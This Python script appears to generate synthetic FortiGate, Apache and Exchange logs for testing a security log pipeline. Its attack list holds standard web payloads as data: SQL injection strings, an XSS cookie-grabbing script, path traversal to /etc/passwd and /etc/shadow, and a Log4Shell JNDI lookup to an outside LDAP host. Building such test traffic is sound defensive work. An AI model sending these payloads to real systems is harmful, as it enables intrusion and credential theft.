"""OmniSync live log generator (enterprise baseline traffic).

Appends 3-7 raw logs per second to logs/dummy_raw.log in each vendor's native format:
    FortiGate   FortiOS key=value syslog (traffic accept/deny, IPS, botnet)
    Apache      combined log format + %D response time (+ WAF-captured request body on attacks)
    MS-Exchange message-tracking style key="value" records (inbound/outbound mail, phishing)
Occasionally a known malicious IP starts a burst of WAF/IPS-blocked web attacks.

Usage (from backend/ with the venv activated):
    python log_generator.py
Stop with Ctrl+C.
"""

import random
import time
import uuid
from dataclasses import dataclass
from datetime import datetime
from pathlib import Path

RAW_LOG_PATH = Path(__file__).resolve().parent / "logs" / "dummy_raw.log"

TICK_SECONDS = 1.0
LOGS_PER_TICK = (3, 7)
BURST_START_PROBABILITY = 0.12
BURST_DURATION_TICKS = (3, 6)
BURST_LOGS_PER_TICK = (2, 4)
VENDOR_WEIGHTS = {"fortigate": 55, "apache": 30, "exchange": 15}

FORTIGATE_DEVICE = {"devname": "FG-200F-HQ", "devid": "FG200FT921904217"}
VDOM = "root"
DMZ_WEB_SERVER = "172.16.10.20"
COMPANY_DOMAIN = "omnisync.io"
EXCHANGE_HOST = "EXCH01.omnisync.local"

MALICIOUS_IPS = [
    "192.168.1.100",
    "185.220.101.45",
    "91.240.118.172",
    "45.155.205.233",
    "222.186.15.101",
    "61.177.172.140",
]
C2_SERVERS = ["45.137.21.9", "194.26.29.113", "91.92.240.77"]


@dataclass(frozen=True)
class TrafficProfile:
    service: str
    proto: int
    dstport: int
    policyid: int
    destinations: tuple[str, ...]
    sentbyte: tuple[int, int]
    rcvdbyte: tuple[int, int]
    duration: tuple[int, int]
    weight: int


OUTBOUND_PROFILES = [
    TrafficProfile("HTTPS", 6, 443, 1, ("142.250.196.110", "52.97.146.162", "20.190.160.20", "13.107.42.14", "104.18.32.47"),
                   (900, 64_000), (2_400, 2_500_000), (1, 180), 55),
    TrafficProfile("DNS", 17, 53, 3, ("8.8.8.8", "1.1.1.1", "168.126.63.1"), (58, 120), (74, 512), (0, 1), 25),
    TrafficProfile("HTTP", 6, 80, 1, ("23.215.0.136", "151.101.1.69"), (420, 3_200), (1_200, 480_000), (1, 30), 8),
    TrafficProfile("NTP", 17, 123, 3, ("20.101.57.9", "162.159.200.1"), (76, 76), (76, 76), (0, 0), 4),
    TrafficProfile("SMTP", 6, 25, 20, ("40.107.22.52", "209.85.233.27"), (2_800, 980_000), (600, 2_400), (2, 15), 3),
]
INBOUND_WEB_PROFILE = TrafficProfile("HTTPS", 6, 443, 12, (DMZ_WEB_SERVER,), (600, 9_000), (2_000, 350_000), (0, 25), 5)

# (service, dstport, threat_name, threat_category, severity)
POLICY_DENY_RULES = [
    ("RDP", 3389, "Inbound.RDP.Access", "Unauthorized Access", "high"),
    ("SMB", 445, "SMB.Port.Scan", "Reconnaissance", "medium"),
    ("SSH", 22, "SSH.Brute.Force", "Brute Force", "high"),
    ("TELNET", 23, "Telnet.Mirai.Login", "Brute Force", "high"),
    ("MS-SQL", 1433, "MSSQL.Port.Scan", "Reconnaissance", "medium"),
]
# (threat_name, threat_category, severity)
IPS_SIGNATURES = [
    ("SQL.Injection", "Web Application Attack", "critical"),
    ("XSS.Cross.Site.Scripting", "Web Application Attack", "high"),
    ("Apache.HTTP.Server.cgi-bin.Path.Traversal", "Web Application Attack", "critical"),
    ("WordPress.Login.Brute.Force", "Brute Force", "high"),
    ("Apache.Log4j.Error.Message.Remote.Code.Execution", "Remote Code Execution", "critical"),
]

BROWSER_USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/129.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/129.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_6) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.6 Safari/605.1.15",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.6 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:131.0) Gecko/20100101 Firefox/131.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/129.0.0.0 Safari/537.36 Edg/129.0.0.0",
    "Mozilla/5.0 (Linux; Android 14; SM-S921N) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/129.0.0.0 Mobile Safari/537.36",
]
CRAWLER_USER_AGENT = "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)"
HEALTH_CHECK_USER_AGENT = "kube-probe/1.30"
REFERERS = ["-", "-", "https://www.google.com/", "https://www.bing.com/", f"https://{COMPANY_DOMAIN}/", f"https://{COMPANY_DOMAIN}/products"]

# (method, uri, status_code, response_size range, weight)
BENIGN_REQUESTS = [
    ("GET", "/", 200, (9_800, 14_500), 30),
    ("GET", "/index.html", 200, (9_800, 14_500), 10),
    ("GET", "/images/logo.png", 200, (18_000, 24_000), 12),
    ("GET", "/images/logo.png", 304, (0, 0), 8),
    ("GET", "/static/css/main.css", 304, (0, 0), 8),
    ("GET", "/static/js/app.bundle.js", 200, (180_000, 260_000), 8),
    ("GET", "/products", 301, (230, 250), 6),
    ("GET", "/api/v1/products?page=2", 200, (3_200, 7_800), 6),
    ("POST", "/api/v1/auth/login", 200, (420, 640), 5),
    ("GET", "/favicon.ico", 304, (0, 0), 5),
]

ATTACK_TOOL_USER_AGENTS = {
    "sqlmap": "sqlmap/1.5#stable (http://sqlmap.org)",
    "curl": "curl/7.68.0",
    "requests": "python-requests/2.25.1",
    "nikto": "Mozilla/5.00 (Nikto/2.1.6) (Evasions:None) (Test:007154)",
    "zgrab": "Mozilla/5.0 zgrab/0.x",
    "go": "Go-http-client/1.1",
}


@dataclass(frozen=True)
class WebAttack:
    method: str
    uri: str
    status_code: int
    tool: str
    signature: tuple[str, str, str] | None = None
    request_body: str | None = None


WAF_BLOCKED_ATTACKS = [
    WebAttack("GET", "/index.php?id=1'%20OR%20'1'='1", 403, "sqlmap", IPS_SIGNATURES[0]),
    WebAttack("GET", "/products.php?cat=1%20UNION%20SELECT%20username,password%20FROM%20users--", 403, "sqlmap", IPS_SIGNATURES[0]),
    WebAttack("GET", "/search?q=%3Cscript%3Ealert(document.cookie)%3C/script%3E", 403, "requests", IPS_SIGNATURES[1]),
    WebAttack("GET", "/cgi-bin/../../../../etc/passwd", 403, "curl", IPS_SIGNATURES[2]),
    WebAttack("POST", "/wp-login.php", 401, "requests", IPS_SIGNATURES[3], "log=admin&pwd=P%40ssw0rd123&wp-submit=Log+In"),
    WebAttack("POST", "/api/v1/auth/login", 401, "requests", IPS_SIGNATURES[0], '{"username":"admin\' OR 1=1--","password":"x"}'),
    WebAttack("GET", "/?x=${jndi:ldap://45.155.205.233:1389/Exploit}", 403, "go", IPS_SIGNATURES[4]),
]
SCANNER_PROBES = [
    WebAttack("GET", "/.env", 404, "curl"),
    WebAttack("GET", "/.git/config", 404, "zgrab"),
    WebAttack("GET", "/phpmyadmin/index.php", 404, "nikto"),
    WebAttack("GET", "/wp-admin/install.php", 404, "requests"),
    WebAttack("GET", "/api/v1/export?file=../../../../etc/shadow", 500, "curl"),
]

EMPLOYEES = ["j.kim", "s.park", "h.lee", "m.choi", "y.jung", "d.kang", "e.yoon", "w.han"]
PARTNER_SENDERS = [
    ("sales@partner-tech.co.kr", "211.233.15.40"),
    ("pm@vendorsoft.com", "40.107.22.52"),
    ("noreply@github.com", "192.30.252.205"),
    ("calendar-notification@google.com", "209.85.220.41"),
    ("no-reply@zoom.us", "170.114.10.85"),
]
BUSINESS_SUBJECTS = [
    "Re: Weekly Report",
    "Meeting Invitation: Q4 Planning",
    "FW: Contract Draft v3",
    "Re: Server Maintenance Schedule",
    "Monthly Security Newsletter",
    "Re: Budget Review",
    "[GitHub] A new pull request was opened",
]
BUSINESS_ATTACHMENTS = ["Weekly_Report_W41.pdf", "Q4_Planning.pptx", "Contract_Draft_v3.docx", "Budget_2027.xlsx"]


@dataclass(frozen=True)
class PhishingCampaign:
    sender: str
    client_ip: str
    subject: str
    attachment_name: str | None
    verdict: str


PHISHING_CAMPAIGNS = [
    PhishingCampaign("admin@paypal-update-info.com", "185.234.219.44", "Urgent: Password Expiry", "Account_Verify.html", "Phish"),
    PhishingCampaign("billing@invoice-docusign.net", "193.42.33.17", "Invoice #9921", "invoice.exe", "Malware"),
    PhishingCampaign("hr-team@omnisync-benefits.com", "45.95.147.236", "2026 Salary Adjustment Notice", "report.xlsm", "Malware"),
    PhishingCampaign("no-reply@micros0ft-security.com", "103.151.122.9", "Unusual Sign-in Activity Detected", None, "Phish"),
    PhishingCampaign("ceo.office@omnisync-corp.com", "141.98.10.61", "Wire Transfer Request - Confidential", None, "Phish"),
    PhishingCampaign("dhl-express@dhl-tracking-kr.com", "5.188.206.14", "DHL Shipment Notification #4491", "DHL_Label.iso", "Malware"),
]


@dataclass
class AttackBurst:
    source_ip: str
    remaining_ticks: int


def random_public_ip() -> str:
    return f"{random.randint(11, 223)}.{random.randint(0, 255)}.{random.randint(0, 255)}.{random.randint(1, 254)}"


def random_internal_host() -> str:
    return f"10.10.{random.randint(1, 4)}.{random.randint(10, 250)}"


def ephemeral_port() -> int:
    return random.randint(1024, 65535)


def escape_quoted(value: str) -> str:
    return value.replace("\\", "\\\\").replace('"', '\\"')


def format_key_values(fields: dict[str, object]) -> str:
    return " ".join(
        f"{key}={value}" if isinstance(value, int) or key.endswith("ip") else f'{key}="{escape_quoted(str(value))}"'
        for key, value in fields.items()
    )


def fortigate_log(now: datetime, fields: dict[str, object]) -> str:
    return f"date={now:%Y-%m-%d} time={now:%H:%M:%S} {format_key_values({**FORTIGATE_DEVICE, **fields})}"


def fortigate_traffic_log(now: datetime, srcip: str, profile: TrafficProfile) -> str:
    return fortigate_log(now, {
        "logid": "0000000013", "type": "traffic", "subtype": "forward", "level": "notice", "vd": VDOM,
        "srcip": srcip, "srcport": ephemeral_port(), "dstip": random.choice(profile.destinations),
        "dstport": profile.dstport, "policyid": profile.policyid, "proto": profile.proto, "action": "accept",
        "service": profile.service, "app": profile.service, "duration": random.randint(*profile.duration),
        "sentbyte": random.randint(*profile.sentbyte), "rcvdbyte": random.randint(*profile.rcvdbyte),
    })


def fortigate_policy_deny_log(now: datetime, srcip: str) -> str:
    service, dstport, threat_name, category, severity = random.choice(POLICY_DENY_RULES)
    return fortigate_log(now, {
        "logid": "0000000013", "type": "traffic", "subtype": "forward", "level": "warning", "vd": VDOM,
        "srcip": srcip, "srcport": ephemeral_port(), "dstip": DMZ_WEB_SERVER, "dstport": dstport,
        "policyid": 0, "proto": 6, "action": "deny", "service": service, "app": service,
        "attack": threat_name, "threatcat": category, "severity": severity,
        "duration": 0, "sentbyte": 0, "rcvdbyte": 0,
    })


def fortigate_ips_log(now: datetime, srcip: str, signature: tuple[str, str, str]) -> str:
    threat_name, category, severity = signature
    return fortigate_log(now, {
        "logid": "0419016384", "type": "utm", "subtype": "ips", "eventtype": "signature", "level": "alert",
        "vd": VDOM, "severity": severity, "srcip": srcip, "srcport": ephemeral_port(), "dstip": DMZ_WEB_SERVER,
        "dstport": 443, "policyid": 12, "proto": 6, "action": "dropped", "service": "HTTPS", "app": "HTTPS",
        "attack": threat_name, "attackid": random.randint(10_000, 60_000), "threatcat": category,
    })


def fortigate_botnet_log(now: datetime, srcip: str) -> str:
    return fortigate_log(now, {
        "logid": "0419016385", "type": "utm", "subtype": "ips", "eventtype": "botnet", "level": "alert",
        "vd": VDOM, "severity": "critical", "srcip": srcip, "srcport": ephemeral_port(),
        "dstip": random.choice(C2_SERVERS), "dstport": random.choice([443, 8080, 4444]), "policyid": 1, "proto": 6,
        "action": "dropped", "service": "HTTPS", "app": "Cobalt.Strike.Beacon",
        "attack": "Botnet.C2", "threatcat": "Botnet C&C",
    })


def apache_log(
    now: datetime,
    client_ip: str,
    method: str,
    uri: str,
    status_code: int,
    response_size: int,
    referer: str,
    user_agent: str,
    request_body: str | None = None,
) -> str:
    request_time = now.astimezone().strftime("%d/%b/%Y:%H:%M:%S %z")
    size_field = str(response_size) if response_size > 0 else "-"
    duration_us = random.randint(900, 18_000) if status_code >= 400 else random.randint(1_200, 240_000)
    line = (
        f'{client_ip} - - [{request_time}] "{escape_quoted(f"{method} {uri} HTTP/1.1")}" {status_code} {size_field} '
        f'"{escape_quoted(referer)}" "{escape_quoted(user_agent)}" {duration_us}'
    )
    return f'{line} "{escape_quoted(request_body)}"' if request_body is not None else line


def apache_benign_log(now: datetime) -> str:
    method, uri, status_code, size_range, _ = random.choices(BENIGN_REQUESTS, weights=[r[4] for r in BENIGN_REQUESTS])[0]
    roll = random.random()
    if roll < 0.06:
        return apache_log(now, "10.10.0.5", "GET", "/api/v1/health", 200, 47, "-", HEALTH_CHECK_USER_AGENT)
    user_agent = CRAWLER_USER_AGENT if roll < 0.12 else random.choice(BROWSER_USER_AGENTS)
    return apache_log(
        now, random_public_ip(), method, uri, status_code, random.randint(*size_range), random.choice(REFERERS), user_agent
    )


def apache_attack_log(now: datetime, client_ip: str, attack: WebAttack) -> str:
    response_size = random.randint(180, 320) if attack.status_code != 500 else random.randint(520, 640)
    return apache_log(
        now, client_ip, attack.method, attack.uri, attack.status_code, response_size, "-",
        ATTACK_TOOL_USER_AGENTS[attack.tool], attack.request_body,
    )


def exchange_log(now: datetime, fields: dict[str, object]) -> str:
    record = ", ".join(f'{key}="{escape_quoted(str(value))}"' for key, value in fields.items() if value is not None)
    return f"{now:%Y-%m-%d %H:%M:%S} MS-Exchange: {record}"


def message_id(domain: str) -> str:
    return f"<{uuid.uuid4().hex[:24].upper()}@{domain}>"


def exchange_business_log(now: datetime) -> str:
    employee = f"{random.choice(EMPLOYEES)}@{COMPANY_DOMAIN}"
    if random.random() < 0.6:
        sender, client_ip = random.choice(PARTNER_SENDERS)
        direction, recipient, domain = "Inbound", employee, sender.split("@")[1]
    else:
        partner, _ = random.choice(PARTNER_SENDERS)
        sender, recipient, client_ip, direction, domain = employee, partner, random_internal_host(), "Outbound", EXCHANGE_HOST
    return exchange_log(now, {
        "MessageId": message_id(domain), "Direction": direction, "ClientIp": client_ip,
        "Sender": sender, "Recipient": recipient, "Subject": random.choice(BUSINESS_SUBJECTS),
        "AttachmentName": random.choice(BUSINESS_ATTACHMENTS) if random.random() < 0.3 else None,
        "SpamScore": f"{random.uniform(0.1, 2.5):.1f}", "Verdict": "Clean",
        "SizeKB": random.randint(12, 2_400), "Status": "Delivered",
    })


def exchange_phishing_log(now: datetime, campaign: PhishingCampaign | None = None) -> str:
    campaign = campaign or random.choice(PHISHING_CAMPAIGNS)
    return exchange_log(now, {
        "MessageId": message_id(campaign.sender.split("@")[1]), "Direction": "Inbound", "ClientIp": campaign.client_ip,
        "Sender": campaign.sender, "Recipient": f"{random.choice(EMPLOYEES)}@{COMPANY_DOMAIN}",
        "Subject": campaign.subject, "AttachmentName": campaign.attachment_name,
        "SpamScore": f"{random.uniform(7.0, 9.9):.1f}", "Verdict": campaign.verdict,
        "SizeKB": random.randint(18, 900), "Status": "Dropped" if campaign.verdict == "Malware" else "Quarantined",
    })


def baseline_fortigate_log(now: datetime) -> str:
    roll = random.random()
    if roll < 0.06:
        return fortigate_policy_deny_log(now, random_public_ip())
    if roll < 0.075:
        return fortigate_ips_log(now, random_public_ip(), random.choice(IPS_SIGNATURES))
    if roll < 0.08:
        return fortigate_botnet_log(now, random_internal_host())
    if roll < 0.15:
        return fortigate_traffic_log(now, random_public_ip(), INBOUND_WEB_PROFILE)
    profile = random.choices(OUTBOUND_PROFILES, weights=[p.weight for p in OUTBOUND_PROFILES])[0]
    return fortigate_traffic_log(now, random_internal_host(), profile)


def baseline_apache_log(now: datetime) -> str:
    if random.random() < 0.08:
        return apache_attack_log(now, random_public_ip(), random.choice(SCANNER_PROBES))
    return apache_benign_log(now)


def baseline_exchange_log(now: datetime) -> str:
    return exchange_phishing_log(now) if random.random() < 0.06 else exchange_business_log(now)


BASELINE_LOG_FACTORIES = {"fortigate": baseline_fortigate_log, "apache": baseline_apache_log, "exchange": baseline_exchange_log}


def baseline_log(now: datetime) -> str:
    vendor = random.choices(list(VENDOR_WEIGHTS), weights=list(VENDOR_WEIGHTS.values()))[0]
    return BASELINE_LOG_FACTORIES[vendor](now)


def attack_log(now: datetime, source_ip: str) -> str:
    attack = random.choice(WAF_BLOCKED_ATTACKS)
    if random.random() < 0.5 and attack.signature:
        return fortigate_ips_log(now, source_ip, attack.signature)
    return apache_attack_log(now, source_ip, attack)


def maybe_start_burst(active_bursts: list[AttackBurst]) -> AttackBurst | None:
    if random.random() >= BURST_START_PROBABILITY:
        return None
    busy_ips = {burst.source_ip for burst in active_bursts}
    candidates = [ip for ip in MALICIOUS_IPS if ip not in busy_ips]
    if not candidates:
        return None
    return AttackBurst(random.choice(candidates), random.randint(*BURST_DURATION_TICKS))


def generate_tick(now: datetime, active_bursts: list[AttackBurst]) -> list[str]:
    total_logs = random.randint(*LOGS_PER_TICK)
    lines = []
    for burst in active_bursts:
        burst_count = min(random.randint(*BURST_LOGS_PER_TICK), total_logs - len(lines))
        lines.extend(attack_log(now, burst.source_ip) for _ in range(burst_count))
        burst.remaining_ticks -= 1
    while len(lines) < total_logs:
        lines.append(baseline_log(now))
    random.shuffle(lines)
    return lines


def append_lines(lines: list[str]) -> None:
    with RAW_LOG_PATH.open("a", encoding="utf-8", newline="\n") as log_file:
        log_file.write("".join(f"{line}\n" for line in lines))


def run() -> None:
    RAW_LOG_PATH.parent.mkdir(exist_ok=True)
    active_bursts: list[AttackBurst] = []
    print(f"[generator] writing to {RAW_LOG_PATH} (Ctrl+C to stop)")

    while True:
        tick_started = time.monotonic()
        now = datetime.now()

        if new_burst := maybe_start_burst(active_bursts):
            active_bursts.append(new_burst)
            print(f"[generator] {now:%H:%M:%S} attack burst started from {new_burst.source_ip}")

        try:
            lines = generate_tick(now, active_bursts)
            append_lines(lines)
            print(f"[generator] {now:%H:%M:%S} +{len(lines)} logs")
        except OSError as error:
            print(f"[generator] write failed, retrying next tick: {error}")

        active_bursts = [burst for burst in active_bursts if burst.remaining_ticks > 0]
        time.sleep(max(0.0, TICK_SECONDS - (time.monotonic() - tick_started)))


if __name__ == "__main__":
    try:
        run()
    except KeyboardInterrupt:
        print("\n[generator] stopped")
